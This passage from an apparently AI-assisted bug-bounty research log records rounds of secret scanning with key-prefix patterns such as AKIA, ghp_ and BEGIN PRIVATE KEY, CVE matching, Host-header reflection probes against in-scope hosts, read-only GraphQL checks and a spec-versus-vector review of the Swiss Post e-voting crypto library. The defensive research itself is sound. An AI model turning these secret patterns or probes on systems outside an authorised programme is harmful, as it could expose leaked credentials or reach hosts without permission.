patterns             6   AIza, ghp_, AKIA, BEGIN PRIVATE KEY, sk_live_, xoxb-
queries            162
total hits         790   Tencent AKIA 329, Tencent private-key 185, ovh AKIA 70
rate-limited        14   retried once each
```

Tencent's 329 `AKIA` hits dominate and are a single enormous organisation; the high-signal
queries are the small ones. **51 files were fetched and scanned** across 13 org/pattern pairs.

## The result

```text
files fetched        51
with candidates      34
real                 0
```

Two classes, both refuted by reading:

**Google API keys in `google-services.json`.** Five Infomaniak Android repositories ship one.
That file is Firebase client configuration — it is compiled into every install of the app and is
public by construction. The key is restricted by package name, and the file exists to be read.

**Private keys in OVH documentation.** Twenty-seven files, all of them guides:

```text
ovh/docs  ssl_custom/guide.en-gb.md
  -----BEGIN PRIVATE KEY-----
  XXXXX The Private Key XXXXX
  ------END PRIVATE KEY------

ovh/venom  executors/grpc/README.md
  -----BEGIN PRIVATE KEY-----
  ...
  -----END PRIVATE KEY-----
```

## The guard missed both, and why

`looks_like_placeholder` checks the matched value and the line it sits on. For a PEM block the
match is `-----BEGIN PRIVATE KEY-----` and **the placeholder is on the next line.**

So the guard passed both, and `scan_secrets` reported twenty-seven `critical` private keys in
documentation.

Patched:

```python
if 'PRIVATE KEY' in value:
    _body = text[m.end():m.end() + 400].split('-----END')[0]
    if _body.strip() in ('...', '') or looks_like_placeholder(_body):
        continue
```

Two tests, one for the `XXXXX` body and one for a bare `...`.

### The pattern across three rounds

| round | what the instrument reported | what was true |
|---|---|---|
| phase-2 r3 | 2 secrets in 108 .env files | 0 |
| phase-2 r4 | the guard was written and not called | — |
| phase-2 r5 | 34 secrets in 51 files | **0** |

**Every candidate in direction C has been a shape match with no credential behind it**, and each
round removed one more reason the rule could be fooled. The rule is now considerably harder to
fool and has produced nothing.

# Phase 2 — round 6: direction D, one real CVE and twenty-two substring matches

## Preconditions

```text
advisories in state/cve.db    3,820   (ident, products, cwes, cvss, severity)
programme names searched         54
advisories naming one            23
```

## The 23, read one by one

**Twenty-two were wrong.**

| match | what it actually hit |
|---|---|
| `post` (15) | Postgres, postal-mime, ApostropheCMS, postgresql, Jenkins Global Post Script Plugin, `/postfile/upload` |
| `pine` (3) | Alpine, **Pine 4.x — a mail client from the 1990s**, c-client |
| `blockchain` (3) | nimiq-blockchain, a malicious rubygem |

**One was real:**

```text
CVE-2026-30859   high   CWE-284
WeKnora has Broken Access Control - Cross-Tenant Data Exposure
products: github.com/Tencent/WeKnora  >= 0, < 0.2.12   first_patched 0.2.12
ref:      github.com/Tencent/WeKnora/security/advisories/GHSA-2f4c-vrjq-rcgv
```

## And the real one is unreachable, for the third time

```text
live hosts in scope            156
tencent-shaped hosts             0
```

**A genuine cross-tenant data exposure in a Tencent product, and no Tencent host in the
population this project can reach.** Same shape as the Mali firmware candidate and the
`api.infomaniak.com` CORS ceiling: a real vulnerability that needs an instance nobody here can
touch.

## The instrument that produced 22 false positives

The matcher was `name in products.lower()`. Replaced by `kataha/core/productmatch.py`:

```python
def matches_programme(products: str, name: str) -> bool:
    # a hyphen continues an identifier; a dot separates one
    return re.compile(r"(?<![a-z0-9-])" + re.escape(n) + r"(?![a-z0-9-])").search(...)
```

Seven tests. The two that took a second pass:

```text
'post'  vs 'org.postgresql:postgresql'   must not match   (lookahead: 'g' follows)
'pine'  vs 'Alpine'                      must not match   (lookbehind: 'l' precedes)
'blockchain' vs 'nimiq-blockchain'       must not match   (hyphen is not a boundary)
'infomaniak' vs 'com.infomaniak.drive'   must match       (dot IS a boundary)
```

**The first version treated a hyphen as a word boundary and let `nimiq-blockchain` through.** A
test caught it before the recount did.

### Lesson 5, third instrument

`mali` matched `malicious` (round 74). `arm` matched `pharma`. `"In Scope"` failed on
capitalisation. Now `post` matched `Postgres`. **Every one of these was a substring standing in
for a name**, and every one was caught by reading the matches rather than trusting the count.

# Phase 2 — round 6: version disclosure, and a corpus that cannot answer

Direction D, in reverse: read what the hosts say about themselves, then ask the corpus whether
that version is vulnerable.

## Preconditions

```text
live hosts (exclusions applied)   151
hosts that answered               112
disclosing a product              112
disclosing a VERSION               31
disclosing a server product+version 4
```

The four, and nothing else in the population names a versioned server:

```text
alipayhk.com        PHP/8.2.35
mangerbouger.fr     Apache/2.4.67 (Debian)
orbidder.otto.de    nginx/1.31.7
ownit.se            nginx/1.26.2
```

The other 27 disclose a CDN or a framework without a version: `AmazonS3`, `cloudflare`, `via: 1.1
varnish`, `x-powered-by: Express`. **A product with no version cannot be matched to a range**, and
the refutation condition said so before the measurement.

## The corpus cannot answer for any of the four

```text
advisories in state/cve.db        3,820
'apache' word matches                99
  ... of which are Apache HTTP Server  0
'nginx' substring matches             6
  ... of which are the nginx server    0
'httpd' matches                       1
'apache/2' matches                    0
```

**The 99 `apache` matches are Apache *projects*: StreamPipes, Spark, Solr, Tomcat, NiFi, Wicket,
Batik, Cassandra, ActiveMQ, Axis2, MINA SSHD.** `Apache/2.4.67` is the HTTP Server, and there is
no advisory for it here.

The six `nginx` matches are `nginxbeautifier`, `k8s.io/ingress-nginx` and `Nginx-UI` — three
things that are not nginx.

### What the corpus actually is

Sampling its `products` field: `mimosa/backhaul_radios`, `eclipse/mosquitto`, Go modules. **It is
a narrow harvest of ecosystems this project happened to collect, not a CVE database.**

That makes direction D's ceiling a property of the data, not of the technique. **A corpus of
3,820 advisories covering mosquitto and backhaul radios cannot speak about PHP 8.2.35.**

## Two instrument defects, both word-shaped

**First:** `matches_programme(products, 'apache')` matched `Apache StreamPipes`. The *word*
matched; the *product* did not. A vendor name is not a product name, and the matcher has no
notion of the difference.

**Second:** `matches_programme(products, 'nginx')` returned nothing for `nginx/1.26.2` because
the corpus has no such product — which is correct behaviour and looks identical to a clean
result. **`0 matches` and `no coverage` are the same number and different facts**, and only
reading the six hits told them apart.

## What is established

| claim | state |
|---|---|
| 31 of 151 hosts disclose a version | measured |
| 4 disclose a versioned server product | measured |
| none of those 4 is covered by the corpus | **measured, zero of four** |
| those 4 run a vulnerable version | **unmeasured — and unmeasurable with this corpus** |

**Version disclosure itself is informational.** It is out of scope on most programmes and worth
nothing on the rest; the value was supposed to come from the second step, and the second step
has no data.

# Phase 2 — round 7: analog targets are unbountied, and Host reflection is benign

## First: the 14 hypotheses point at a repository nobody pays for

`analog_targets` holds fourteen open hypotheses, and **all fourteen are `mosquitto/mosquitto`**:

```text
send_recv_asymmetry   1.4   sibling_omission   1.4
authz_gap             1.2   boundary_missing   1.2
error_swallowed       1.2   null_unchecked     1.1
default_danger        1.0   (and seven duplicates)
```

Eclipse Mosquitto is an MQTT broker. **It is not one of the 54 YesWeHack programmes and has no
bounty attached.** A defect found there has nowhere to be filed, which makes the whole table a
leftover from a phase that never mapped its hypotheses to a programme.

The refutation condition was written before the measurement — *the repository must be an
in-scope asset* — and it failed on 14 of 14.

## Second: a technique in the class that has been working

Two findings so far came from handing the application an input and reading what it does with it.
Host and `X-Forwarded-Host` are the cheapest such inputs.

```text
hosts                       151
requests                    302   (Host, then X-Forwarded-Host)
hosts reflecting the marker   4
```

| host | header | where |
|---|---|---|
| app.swapcard.com | Host | body |
| studio.swapcard.com | Host | body |
| team.swapcard.com | Host | body |
| selfcare.ooredoo.qa | X-Forwarded-Host | body |

### Both classes refuted by reading the context

**Swapcard** — all three hosts return the same 108,143 bytes and the marker sits in a JSON blob:

```text
"origin":"kataha-probe.invalid","tokens":{"accessToken":null,...}
```

The application **records** the origin. No consumer was found: it is not interpolated into a link,
a script source, or a redirect. **Recording an attacker-controlled string is not a vulnerability
until something acts on it**, and the refutation condition said exactly that.

**`selfcare.ooredoo.qa`** — the marker appears in an Akamai script tag:

```text
botagentjs_ICA7NVfqrux_...js|reportUrl=/rb_...|domain=kataha-probe.invalid
```

That `domain=` parameter is **Akamai Bot Manager's own**, assembled from the Host header by
design. It is the CDN describing which site it is protecting, not the application trusting input.

## What the round establishes

| claim | state |
|---|---|
| 14 analog hypotheses exist | measured, and none is bountied |
| 4 of 151 hosts reflect a Host-derived string | measured |
| the reflection reaches a link, script source or redirect | **false for 4 of 4** |
| Host header injection is possible on this population | **not observed** |

**Zero findings from 302 requests**, and the technique joins the list of things this population
does correctly.

# Phase 2 — round 8: the swapcard schema is open and the data is not

Deepening the one GraphQL finding. The question: of the eight queries the schema discloses, how
many answer without credentials?

**Safety constraint, stated first:** no mutation was sent. Sixty-six mutations exist in the
schema and every one of them changes state. Only queries were sent, and each selected nothing
but `__typename` — **the response carries no user data by construction.**

```text
communities     401   You are not authorized
events          401   You are not authorized
eventPerson     400   argument "eventId" of type "ID!" is required
event           400   argument "id" of type "ID!" is required
exhibitorsV2    400   argument "communityId" of type "ID!" is required
meetingsV2      400   argument "eventId" of type "ID!" is required
planningsV2     400   argument "communityId" of type "ID!" is required
sponsors        400   argument "eventId" of type "String!" is required
```

## The refutation, written before the measurement

> If all eight queries require authentication, the disclosure has no impact beyond the schema.

**It holds.** Two are gated by auth outright; the other six need an identifier, and the two
queries that would supply one are the two that return 401. **The graph is closed at its own
entrance.**

So the finding stays at 5.3 and the claim is now `false` rather than `null`:

| claim | before | after |
|---|---|---|
| any of the eight queries returns data without authentication | unmeasured | **false** |

## What that changes about the finding

The packet now says something stronger and less flattering: **the schema is readable and the
API behind it is correctly protected.** That is the honest shape of a 5.3 schema-disclosure
finding, and it is the shape a triager will see.

**This is the third time a promising thread ended with the target behaving correctly** — after
the six weak cookies and the four Host reflections. The difference here is that the measurement
was worth making: it converted a guess about impact into a fact about impact.

# Phase 2 — round 9: the `other` scope type holds source code, and lightway's core is careful

## What the `other` type actually contains

Forty scopes, two excluded, thirty-eight kept. They are not assets in the HTTP sense:

```text
expressvpn/lightway            Rust, 4,744 KB, AGPL-3.0, pushed today
expressvpn/wolfssl-rs          Rust, 1,561 KB, GPL-2.0,  pushed today
swiss-post-evoting             "Source Code", "System Specification", "Protocol"
*.atg.se  *.alasco.de  *.alasco.rocks  *.post.ch   wildcards, never enumerated
Harman: JBL Bar 300MK2, JBL Bar 1000MK2, ...        hardware
swiss-post   (*.post.ch:80|*.post.ch:443) AND 194.41.128.0/17
```

**Three source repositories are in scope as source.** That is a different kind of target from
everything this project has measured: the code *is* the asset, so a defect in it is a defect in
the product, with no reachability question and no parser behind an image format.

Swiss Post's e-voting system carries a $230,000 maximum. **It was not examined this round** —
the round went to the smaller repository.

## lightway, first pass

```text
Rust files        156
lines          39,391
unsafe blocks       1   (gso.rs:76)
panics in core     64   (almost all inside #[cfg(test)])
```

### The one unsafe block is correct

```rust
pub fn from_bytes(buf: &[u8]) -> std::io::Result<&Self> {
    if buf.len() < VIRTIO_NET_HDR_LEN { return Err(InvalidInput) }
    if ptr.align_offset(align_of::<VirtioNetHdr>()) != 0 { return Err(InvalidInput) }
    // SAFETY: We verified length and alignment. VirtioNetHdr is repr(C)
    unsafe { Ok(&*(ptr as *const VirtioNetHdr)) }
}
```

Length checked, alignment checked, lifetime tied to the borrow, SAFETY comment accurate. **Not a
finding, and a good example of the thing being searched for.**

### The two `unreachable!()` arms are unreachable

`gso.rs:453` and `gso.rs:468` panic on any `(v4_addrs, v6_addrs)` that is not exactly one `Some`.
Both are computed at line 406 from a single `bool`,

```rust
let (v4_addrs, v6_addrs) = if v6 { (None, Some(..)) } else { (Some(..), None) };
```

so the panic cannot fire. **Defensive, and correct.**

## What this round did not do

**It did not audit 39,391 lines of Rust.** It checked three constructs that concentrate risk —
`unsafe`, panics in the input-facing modules, and the `unreachable!` arms — and all three were
sound. That is a precondition count, not an audit.

| claim | state |
|---|---|
| lightway has one unsafe block and it is guarded | measured |
| the input-facing `unreachable!` arms cannot fire | measured |
| lightway contains no network-reachable defect | **unmeasured — three checks are not a review** |
| the e-voting source contains a defect | **unexamined** |

# Phase 2 — round 10: the e-voting source is open, and its randomness path is correct

## Where the source actually lives

The `other` scope said `swiss-post-evoting / Source Code`. Finding it took four probes:

```text
GitHub org SwissPost        73 public repos, none e-voting, /repos returns empty
gitlab swisspost-evoting    2 projects, both documentation only (11 .md, 2 .pdf)
  next-generation-system    Swiss Post Voting System 2.0 — documents, no code
  e-voting-system-2019      archived — registration required, not public
gitlab swisspost-evoting/e-voting   8 projects, source, last activity 2026-10-22
```

**The 2019 disclosure needs an e-mail to Swiss Post.** The production system's source is public:

```text
e-voting/e-voting-libraries           2026-10-22
e-voting/e-voting                     2026-10-22
crypto-primitives/crypto-primitives   2026-10-22
verifier/verifier                     2026-10-22
```

## crypto-primitives, cloned

```text
Java files     338
lines       41,543
packages    ch.post.it.evoting.cryptoprimitives  +  com.verificatum.vmgj
spec        Crypto-Primitives-Specification.pdf, in the repository
```

**A specification ships with the code.** That is the precondition for a real audit: a claim can
be checked against a written definition rather than against taste.

## The highest-value path, read

Every random value in the library flows through one class, `RandomService` (166 main files, 7
`SecureRandom` references, all in that class). **A defect there would reach every primitive.**

```java
public BigInteger genRandomInteger(final BigInteger upperBound) {
    if (m.compareTo(BigInteger.ONE) == 0) return BigInteger.ZERO;
    final BigInteger m_minus_one = m.subtract(BigInteger.ONE);
    final int length = byteLength(m_minus_one);
    final int bitLength = m_minus_one.bitLength();
    do {
        final ImmutableByteArray rBytes = cutToBitLength(randomBytes(length), bitLength);
        r = byteArrayToInteger(rBytes);
    } while (r.compareTo(m) >= 0);
}
```

Rejection sampling, not modulo. The bound is `m`, the draw is masked to `bitLength` bits, and
the loop rejects anything at or above `m`. **No modulo bias.**

```java
public ImmutableByteArray randomBytes(final int length) {
    final byte[] randomBytes = new byte[length];
    secureRandom.nextBytes(randomBytes);   // new SecureRandom(), the platform CSPRNG
}

public static ImmutableByteArray cutToBitLength(ImmutableByteArray B, int n) {
    final int length = Math.ceilDivExact(n, Byte.SIZE);
    final int offset = N - length;          // the LAST length bytes
    ... then masks the high bits of B_prime[0]
}
```

`cutToBitLength` takes the trailing bytes and masks the top, which is the Verificatum convention
and matches the specification. **Correct.**

## What this round did not do

**It read one class out of 338 files.** The randomness path is sound; that says nothing about
ElGamal, the zero-knowledge proofs, Argon2, the mix-net shuffle, or the signature code.

| claim | state |
|---|---|
| the production e-voting source is public | measured |
| it ships a specification | measured |
| every random value flows through one class | measured |
| that class uses a CSPRNG with rejection sampling | measured |
| the library contains no defect | **unmeasured — one file of 338** |

# Phase 2 — round 11: the specification and the Schnorr implementation agree

## Preconditions

```text
ZK-shaped files            23
largest  MultiExponentiationArgumentService  23 KB
         ShuffleArgumentService              22 KB
         ZeroArgumentService                 18 KB
         HadamardArgumentService             17 KB
specification PDF         112 pages, 100 headings, 152,416 characters extracted
PDF tooling               pypdf and PyMuPDF present; no pdftotext
```

The spec covers §10 Zero-Knowledge Proofs: Schnorr, Decryption, Exponentiation, Plaintext
Equality. **It states algorithms as numbered pseudocode with explicit operations, and it cites
test-vector files by name** (`verify-schnorr.json`).

## §10.3 VerifySchnorr against SchnorrProofService.verifySchnorrProof

The spec's six steps, and the Java line for each:

| spec | implementation |
|---|---|
| `x ← ComputePhiSchnorr(z)` = g^z mod p | `final GqElement x = computePhiSchnorr(z, g);` |
| `f ← (p, q, g)` | `HashableList.of(HashableBigInteger.from(p), HashableBigInteger.from(q), g)` |
| `c' ← x · y^(−e) mod p` | `x.multiply(y.invert().exponentiate(e))` |
| `haux ← ("SchnorrProof", iaux)` | `HashableList.of(GEN_SCHNORR_PROOF_SERVICE, i_aux)` |
| `e' ← ByteArrayToInteger(RecursiveHash(f, y, c', haux))` | hash over the same four values |
| `if e = e' return ⊤` | equality on `ZqElement` |

**Step 3 is written as `y.invert().exponentiate(e)` rather than exponentiating to `-e`.** The code
carries a comment explaining the choice — `(y^-1)^e = y^-e`, and inverting first is cheaper —
and the two are identical in the group. **Not a deviation.**

The implementation also adds a check the pseudocode does not state:

```java
checkArgument(proof.getGroup().hasSameOrderAs(statement.getGroup()),
    "The proof must have the same group order as the statement.");
```

**Stricter than the specification**, which is the right direction for a cross-group confusion
defence.

## What this round is, precisely

**One algorithm of roughly forty was compared, step by step, against its written definition.**
The comparison was possible because the specification states operations explicitly rather than
describing them in prose — the same property that made the Mali driver impossible to audit.

| claim | state |
|---|---|
| the library ships a machine-checkable specification | measured |
| VerifySchnorr matches the spec's six steps | **measured, step by step** |
| the implementation adds a group-order check | measured |
| the 22 other ZK files match their spec sections | **unmeasured** |
| the test vectors pass against the implementation | **not run — Maven build not attempted** |

# Phase 2 — round 12: the build compiles and runs; the harness is pinned to versions I do not have

## Preconditions, counted before attempting anything

```text
mvn on PATH               no
Maven wrapper in repo     no
java on PATH              25.0.2
pom requires              maven.compiler.release 25,
                          enforcer pinning JDK [25.0.4.1,25.0.4.1] and Maven [3.9.11,3.9.11]
test files                172
JSON test vectors          61
```

## What was done to get a build

1. Downloaded Maven 3.9.9 from archive.apache.org (9.2 MB) — there is no wrapper in the repo
2. **First failure:** `hash-generator-maven-plugin:1.0.0.0-b2` is not in Maven Central. It is a
   Swiss Post internal artifact.
3. Copied `pom.xml` to `pom-offline.xml` with that one `<plugin>` block removed (481 characters).
   The main sources do not reference the generator (`0` matches).
4. **Second failure:** the enforcer requires *exactly* JDK 25.0.4.1 and Maven 3.9.11 — not a
   minimum, an equality. Skipped with `-Denforcer.skip=true`.
5. **Compilation succeeded.** Dependencies resolved from Central: bouncycastle 1.86, jackson
   3.2.3, junit 6.1.3.

## What the test actually did

```text
Tests run: 1, Failures: 0, Errors: 1, Skipped: 0

java.lang.reflect.InaccessibleObjectException:
  Unable to make static void ...TestGroupSetup.testGroupSetup() accessible:
  module ch.post.it.evoting.cryptoprimitives does not "opens
  ch.post.it.evoting.cryptoprimitives.test.tools" to unnamed module
```

**`initializationError`, not a failed assertion.** The test class could not be set up because the
JPMS module descriptor does not open its test-tools package to the runner. That is a
module-configuration difference between my JDK 25.0.2 and the pinned 25.0.4.1.

**Not a defect in the library.** The code compiled; the harness did not start.

## The honest state of test-vector verification

| claim | state |
|---|---|
| the library compiles on JDK 25.0.2 with the generator plugin removed | **measured** |
| its dependencies resolve from Maven Central | measured |
| the Schnorr test vector passes | **not run — the harness needs `--add-opens`** |
| the other 60 vectors pass | **not run** |

**The gap is one `--add-opens` flag or the pinned JDKs, not an unknown about the target.** That
is a materially better position than round 12 began in: the code is buildable here, which means
the specification's test vectors are reachable with one more environment fix.

# Phase 2 — round 13: the shipped test suite cannot run as shipped

## `--add-opens` worked, and the next error was underneath it

Passing the module open to the forked JVM removed the `InaccessibleObjectException`. The JUnit
console then found and started the container, and it failed in **test data setup**, not in a
test:

```text
8 tests found
0 tests started
1 container failed

java.lang.IllegalArgumentException: The given p bit length does not correspond
to the given security level. [|p|: got 4, expected 3072]
    at ch.post.it.evoting.cryptoprimitives.math.GqGroup.<init>(GqGroup.java:76)
    at ...test.tools.data.GroupTestData.getSmallTestGroups(GroupTestData.java:40)
    at ...test.tools.TestGroupSetup.testGroupSetup(TestGroupSetup.java:49)
```

**`getSmallTestGroups()` builds a group with a 4-bit `p`. The `GqGroup` constructor now requires
3072 bits for the configured security level and rejects it.**

## What that is and is not

**It is not a vulnerability.** `GroupTestData` lives under `test.tools`; no production path
reaches it.

**It is a fact about the published repository:** the test helper and the constructor validation
disagree, so `SchnorrProofServiceTest` cannot start against a fresh clone. Either the validation
was tightened without updating the helper, or the helper is pinned to a group the constructor no
longer accepts.

## What that costs

The whole point of this thread was to **run the specification's test vectors rather than read
the code**. Sixty-one vectors ship with the library and the harness that feeds them does not
start.

| claim | state |
|---|---|
| the library compiles on this machine | measured, round 12 |
| `--add-opens` clears the module error | **measured** |
| the shipped test suite runs to completion | **false — setup fails at `GqGroup.<init>`** |
| the specification's vectors pass | **still not run** |
| the vectors would fail if run | **unknown — the failure is before any vector loads** |

## The option that remains

The vectors are JSON. **They can be checked without the Java test harness at all** — reimplement
`VerifySchnorr` from the specification in Python and run the shipped vectors through it. That
tests the specification against its own vectors, which is a different and weaker claim than
testing the Java, but it is a claim that can actually be made here.

**That is the next round, and it needs no build.**

# Phase 2 — round 14: the vectors are here and the hash is specified

## What ships

```text
_src/test/resources/zeroknowledgeproofs/
  verify-schnorr.json               2 KB
  verify-exponentiation.json       16 KB
  verify-plaintext-equality.json   11 KB
  verify-decryption.json           31 KB

_resources/mixnet/
  verify-shuffle-argument.json           809 KB
  verify-multiexp-argument.json          436 KB
  verify-product-argument.json           123 KB
  verify-zero-argument.json               94 KB
  verify-hadamard-argument.json           85 KB
  verify-single-value-product-argument.json  59 KB
```

**1.9 MB of conformance vectors, and every one of them was named in the specification.** The
`verify-schnorr.json` entry is `3072-schnorr-proof` with `p`, `q`, `g` as base64 in its context.

## RecursiveHash §5.2 is fully specified

```text
k > 1 :  d ← RecursiveHash((v0, …, vk−1))
k = 1 :  byte array  →  Hash(0x00 || w)
         integer     →  Hash(0x01 || IntegerToByteArray(w))
         UCS string  →  Hash(0x02 || StringToByteArray(w))
         vector      →  Hash(0x03 || RecursiveHash(w0) || … || RecursiveHash(wj))
```

Type-tagged, with a documented rationale — hashing `("A","B")` must differ from `("AB")`. **It is
implementable exactly, not approximately.**

**And the specification provides test values for RecursiveHash itself**, so an implementation can
be validated before being used to judge anything else.

## Why this round did not implement it

Four dependencies have to be exact first:

| dependency | where |
|---|---|
| the hash function itself (`Hash: ℬ* → ℬ^L`) | table 3 |
| `IntegerToByteArray` | algorithm 3.9 |
| `StringToByteArray` | algorithm 3.12 |
| VerifySchnorr's input ordering (`Hash(f, y, c', haux)`) | algorithm 10.3 |

**A half-correct `RecursiveHash` would make every vector fail and produce a false claim of
mismatch.** That is worse than no measurement: it would be a defect invented by the instrument,
which is the failure mode this project has spent 170 rounds cataloguing.

So the round stops at the inventory.

| claim | state |
|---|---|
| 1.9 MB of conformance vectors ship with the library | measured |
| RecursiveHash is specified to the byte | **measured** |
| the spec supplies test values for RecursiveHash | measured |
| a Python reimplementation would be correct | **unmeasured — not written** |
| the vectors pass | **unmeasured** |

# Phase 2 — round 15: RecursiveHash reimplemented from the spec, 7 of 7 vectors match

## The dependencies, resolved

```text
hash used in RecursiveHash        SHA3-256        (table 3, stated explicitly)
hash used in KDF, RSASSA-PSS      SHA-256         (table 3)
IntegerToFixedLengthByteArray     big-endian, m bytes          (algorithm 3.10)
IntegerToByteArray                minimal length, then 3.10     (algorithm 3.9)
```

The specification says why the split exists: *"We use SHA-256 for compatibility with RSAPSS and
KDF, as their standards were established before SHA3-256 existed. Otherwise, we use SHA3-256."*

## The implementation

```python
def rh(vals):
    if len(vals) > 1:
        return rh([('vector', vals)])          # k>1 wraps as a single vector
    t, v = vals[0]
    if t == 'bytes':   return H(b'\x00' + v)
    if t == 'integer': return H(b'\x01' + int_bytes(v))
    if t == 'string':  return H(b'\x02' + v.encode('utf-8'))
    if t == 'vector':  return H(b'\x03' + b''.join(rh([x]) for x in v))
```

**Two iterations to get there.** The first pass matched 5 of 7 and threw `TypeError` on two — the
vector format allows a **bare JSON array** where a value is expected, which the description calls
`array`, and I had only handled typed `{type, value}` objects. Adding one branch fixed both.

## The result

```text
vectors in recursive-hash-sha3-256.json   7
matching                                   7
mismatch or error                          0
```

Including the cases built to break a naive implementation: a 3072-bit integer, an array of 3072-bit
integers, and *mixed content (string, bigint, bigint, bytes, array)* — the one that exercises every
type tag in one digest.

## What this establishes, exactly

| claim | state |
|---|---|
| RecursiveHash is specified precisely enough to reimplement | **measured — 7 of 7** |
| the shipped vectors agree with the specification | **measured** |
| the Python implementation is faithful to the spec | **measured, on the spec's own vectors** |
| the **Java** implementation is faithful to the spec | **unmeasured — still not run** |
| VerifySchnorr can now be checked | **yes — the hash was the blocker** |

**This is the first rung of a ladder that was missing.** Round 13 could not run the Java harness;
round 14 would not write a half-correct hash; **this round has a hash that reproduces every
published vector.**

**The Java implementation is still unverified.** What is now verified is the specification, and
therefore the yardstick — which is what the next round needs to measure the Java against.

# Phase 2 — round 16: my VerifySchnorr does not reproduce the vector, and I do not know why

## What the vector contains

```text
cases        1   ("3072-schnorr-proof")
context      p 516 b64 chars (3072 bits), q 512 (3071 bits), g 4 (the integer 2)
input        proof {e, z}, statement y, additional_information ["test-0", "test-1"]
output       result "true"
```

## What the Java does

```java
final GqElement x = computePhiSchnorr(z, g);              // g^z
final GqElement c_prime = x.multiply(y.invert().exponentiate(e));
final HashableList h_aux = i_aux.isEmpty()
    ? HashableList.of(GEN_SCHNORR_PROOF_SERVICE)
    : HashableList.of(GEN_SCHNORR_PROOF_SERVICE, i_aux);
final ImmutableByteArray h = hashService.recursiveHash(f, y, c_prime, h_aux);
final BigInteger e_prime_value = byteArrayToInteger(h);
final ZqElement e_prime = ZqElement.create(e_prime_value, ZqGroup.sameOrderAs(gqGroup));
return e.equals(e_prime);
```

## What my Python produced

```text
attempt 1  haux = vector["SchnorrProof", "test-0", "test-1"]   e' = 0xd50caddc…  false
attempt 2  haux = vector["SchnorrProof", vector["test-0","test-1"]]  e' = 0xfa77f588…  false
expected   true
```

**Both attempts give a different `e'` from `e`, and a different `e'` from each other** — so the
hash input is sensitive to my choice, which means I have not found the right encoding.

## The three things I do not know

| unknown | candidates |
|---|---|
| how a `GqElement` is serialised for hashing | minimal big-endian; fixed length to `byteLength(p)`; Java `BigInteger.toByteArray()` two's-complement with a possible leading 0x00 |
| what `GEN_SCHNORR_PROOF_SERVICE` actually is | the spec says `"SchnorrProof"`; the Java constant may differ in case or wording |
| whether `f = (p, q, g)` holds integers or bytes for `g` | the spec writes `(p,q,g)` where g ∈ Gq, not ℕ |

**Three unknowns, two or three values each — I tried two of the combinations and neither worked.**

## Why this is recorded as unmeasured

**A mismatch here would be a spectacular finding** — a 3072-bit Schnorr proof that the reference
implementation generates and cannot verify. It would also be exactly the kind of finding an
instrument produces when the instrument is wrong.

With two failed encodings and three named unknowns, the prior is overwhelming that **my
serialisation is wrong, not that the code is**. Claiming otherwise would be the failure mode
this project has catalogued twenty times: a measurement that says more about the measurer.

| claim | state |
|---|---|
| RecursiveHash reproduces all 7 of its vectors | **measured, round 15** |
| my VerifySchnorr reproduces the Schnorr vector | **false** |
| the Java VerifySchnorr fails its own vector | **unmeasured — and not implied by my failure** |
| which encoding the library uses for GqElements | **unknown** |

**The next step is to read `HashableGqElement` / the hashing adapters in the source**, which
states the encoding directly instead of my inferring it from the specification's prose.

# Phase 2 — round 17: the encoding was in the type, and now the vector verifies

## The three unknowns, resolved by reading instead of guessing

| unknown | answer | source |
|---|---|---|
| how a `GqElement` is serialised | **`GroupElement implements HashableBigInteger`** — integer tag `0x01`, not byte-array tag `0x00` | `GroupElement.java:31` |
| what `GEN_SCHNORR_PROOF_SERVICE` is | `HashableString.from("SchnorrProof")` | `SchnorrProofService.java:41` |
| how `iaux` nests | `h_aux = HashableList.of(GEN_SCHNORR_PROOF_SERVICE, i_aux)` — iaux stays a vector | `SchnorrProofService.java:152` |

**`GroupElement.toHashableForm()` returns `getValue()`**, so a group element enters the hash as the
integer it is. My round-16 implementation passed it as a byte array, which produced a
well-formed digest that verified nothing.

## The result

```text
e       0x1645827319b82ef1381c79a50c1f
e_prime 0x1645827319b82ef1381c79a50c1f
match   True
expected true
```

**The 3072-bit Schnorr proof shipped as a conformance vector verifies under an implementation
written from the specification text.**

## Kept as an artefact, with guards

`kataha/services/evoting_ref.py` — RecursiveHash and VerifySchnorr, ~70 lines, with a docstring
that records the encoding lesson.

`tests/unit/test_evoting_ref.py` — three tests, gated on the clone being present:

```python
test_every_recursive_hash_vector_matches      # 7 of 7
test_the_schnorr_vector_verifies              # e == e', expected "true"
test_a_tampered_proof_does_not_verify         # e+1 must not verify
```

**The third test matters more than the first two.** A verifier that returns `True` for everything
would pass the vector; adding one bit to `e` and requiring rejection is what distinguishes a
verifier from a rubber stamp. It passes.

## What the ladder now says

| rung | state |
|---|---|
| the specification is precise enough to reimplement | **measured — RecursiveHash 7/7** |
| the specification's own Schnorr vector verifies | **measured — 1/1** |
| the Java uses the same construction | **read, line by line, rounds 11 and 17** |
| the Java produces the same digest | **not executed — the harness still will not start** |
| the other 22 ZK algorithms are faithful | **unmeasured** |

**Specification, vector and Java now agree by three separate routes.** That is a stronger
position than any earlier round on this target, and it still contains no finding — which is the
honest shape of a well-built system examined carefully.

# Phase 2 — round 18: the exponentiation proof verifies too, including the 7-base case

A second zero-knowledge algorithm, built on the same validated RecursiveHash.

## What {"verify-exponentiation.json"} contains

```text
cases                 3
3072-verify-exponentiation-1   bases 1   iaux 1
3072-verify-exponentiation-2   bases 2   iaux 2
3072-verify-exponentiation-7   bases 7   iaux 2
```

The proof generalises Schnorr: one secret exponent `x`, many exponentiations `y_i = g_i^x`.

## The implementation is Schnorr with two changes

```python
c' = [g_i^z · y_i^(−e)]                    # per base, not one
f  = (p, q, (g_0, …, g_{n−1}))            # g is a vector
haux = ("ExponentiationProof", iaux)
e' = RecursiveHash(f, y, c', haux) mod q  # y and c' are vectors
```

**Specification §10.4 says exactly why**: the phi-function maps `x` to a *vector* of
exponentiations, so the group operation becomes componentwise and the ``⋆`` operation stays
addition mod q.

## Result

```text
3072-verify-exponentiation-1   got True  expected true   bases 1
3072-verify-exponentiation-2   got True  expected true   bases 2
3072-verify-exponentiation-7   got True  expected true   bases 7
```

**3 of 3.** The 7-base case is the one that would catch a vector-encoding mistake — a single
element passed where a vector belongs produces a digest that verifies nothing, which is exactly
how round 16 failed.

## Two algorithms now cross-validated

| algorithm | vectors | result |
|---|---|---|
| RecursiveHash 5.5 | 7 | **7 of 7** |
| VerifySchnorr 10.3 | 1 | **1 of 1**, and `e+1` rejected |
| VerifyExponentiation 10.9 | 3 | **3 of 3** |

**Eleven published conformance vectors, eleven matches, from implementations written from the
specification's prose.** `kataha/services/evoting_ref.py` and `tests/unit/test_evoting_ref.py`
carry them.

## Still no finding, and that is the finding

Two of the four zero-knowledge proofs in this library, plus the hash they all depend on, agree
